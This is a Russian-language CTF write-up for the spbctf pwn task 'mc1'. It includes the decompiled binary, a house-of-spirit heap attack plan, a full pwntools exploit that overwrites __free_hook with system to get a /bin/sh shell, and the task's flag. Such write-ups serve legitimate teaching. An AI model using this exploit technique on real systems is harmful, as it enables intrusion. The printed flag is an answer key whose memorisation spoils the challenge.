https://pwn.spbctf.ru/tasks/pwn11_mc1
Описание:
this one is trivial
`nc 109.233.56.90 11805`
**[mc1.elf](https://pwn.spbctf.ru/files/advhp/mc1/mc1.elf)**

Декомпиляция:
``` C
void __fastcall main(int argc, const char **argv, const char **envp)
{
  void *addr_to_free; // [rsp+8h] [rbp-48h] BYREF
  void *heap_leak; // [rsp+10h] [rbp-40h]
  void *a; // [rsp+18h] [rbp-38h]
  void *b; // [rsp+20h] [rbp-30h]
  void *c; // [rsp+28h] [rbp-28h]
  void *a_1; // [rsp+30h] [rbp-20h]
  void *b_1; // [rsp+38h] [rbp-18h]
  void *c_1; // [rsp+40h] [rbp-10h]
  unsigned __int64 canary; // [rsp+48h] [rbp-8h]

  canary = __readfsqword(0x28u);
  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 2, 0);
  setvbuf(stderr, nullptr, 2, 0);

  heap_leak = malloc(0);
  system("md5sum /lib/x86_64-linux-gnu/libc.so.6  && ls -l /lib/x86_64-linux-gnu/libc.so.6 && cat /etc/lsb-release");
  printf("This should help you to get heap base: %p\n", heap_leak);
  printf("This should help you to get libc base: %p\n", &printf);

  a = malloc(0x4D0u);
  read_n(a, 0x4D0);
  b = malloc(0x40u);
  c = malloc(0x40u);
  malloc(0x40u);
  free(c);
  free(b);

  puts("Enter addres passed to free (in hex):");
  __isoc99_scanf("%llx", &addr_to_free);
  getchar();
  free(addr_to_free);

  a_1 = malloc(0x40u);                          // Подмена адреса у b
  read_n(a_1, 0x40);
  b_1 = malloc(0x40u);                          
  read_n(b_1, 0x40);
  c_1 = malloc(0x40u);                          // Замена __free_hook на system
  read_n(c_1, 0x40);
  puts("Ok, bye!");
  free(a);
}
```

Необходимо применить атаку house of spirit.

Подготовка перед атакой:
1. Прочитать md5 хэш libc;
2. Найти версию этой libc через libcdb в pwntools;
3. Найди в libc офсеты `printf`, `__free_hook`, `system`;
4. Запустить бинарь в нужной версией libc и высчитать оффсет чанка размером 4D0 относительно того, что даёт программа. При каждом запуске он будет всегда одинаковый.

Задача: вызвать в функции `free(a);` функцию `system("/bin/sh")`

Шаги атаки:
1. Прочитать адреса кучи и базу libc;
2. Создать фейковый чанк в чанке 0x4D0 по адресу 0x4D0-24, чтобы он был расположен близко к следующему чанку, помимо этого чанка в начало записывается `/bin/sh`, чтобы в будущем вместо `free` на этот чанка вызвать `system` и получить шел;
3. Освободить ранее созданный фейковый чанк;
4. При его аллокации перетереть адрес у следующего чанка на адрес `__free_hook`;
5. Переписать `__free_hook` на `system`;
6. `free(a)` -> `system("/bin/sh")`.

Эксплоит:
``` python
printf_offset = 0x0000000000064e10
__free_hook_offset = 0x00000000001eeb28
system_offset = 0x0000000000055410

chunk_4D0_offset = 16

io = start()

# Чтение адресов
io.recvuntil(b'base: ')
heap_base = int(io.readline()[:-1].decode(), 16)
io.recvuntil(b'base: ')
printf = int(io.readline()[:-1].decode(), 16)
libc_base = printf - printf_offset

__free_hook = libc_base + __free_hook_offset
system = libc_base + system_offset

print('[+] Heap base: ', hex(heap_base))
print('[+] Libc base: ', hex(libc_base))
print('[+] __free_hook addr: ', hex(__free_hook))
print('[+] system addr: ', hex(system))

# Создание фейкового чанка
payload = flat({
    0x0: b'/bin/sh\x00',
    0x4D0-24: p64(0x51)
}, filler=b"\x00", length=0x4D0)
io.send(payload)

# Освобождение фейк чанка
payload = heap_base + chunk_4D0_offset + 0x4D0
io.sendlineafter(b'(in hex):', str(hex(payload)).encode())

# Перепись адреса tcache
# 0x00: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00
# 0x10: 00 00 00 00 00 00 00 00  51 00 00 00 00 00 00 00
# 0x20: ad dr 00 00 00 00 00 00  00 00 00 00 00 00 00 00

payload = flat({
    0x16: p64(0x51),
    0x20: p64(__free_hook)
}, filler=b'\x00', length=0x40)
io.send(payload)

io.sendline(b'a') # ненужный чанк

# Перепись __free_hook на system

payload = flat({
    0x0: p64(system)
}, filler=b'\x00', length=0x40)
io.send(payload)

io.interactive()
```

Запуск:
![[Pasted image 20261219114614.png]]

Ответ: `spbctf{UCaqi7baKiDd8jMR_fyjjccw}`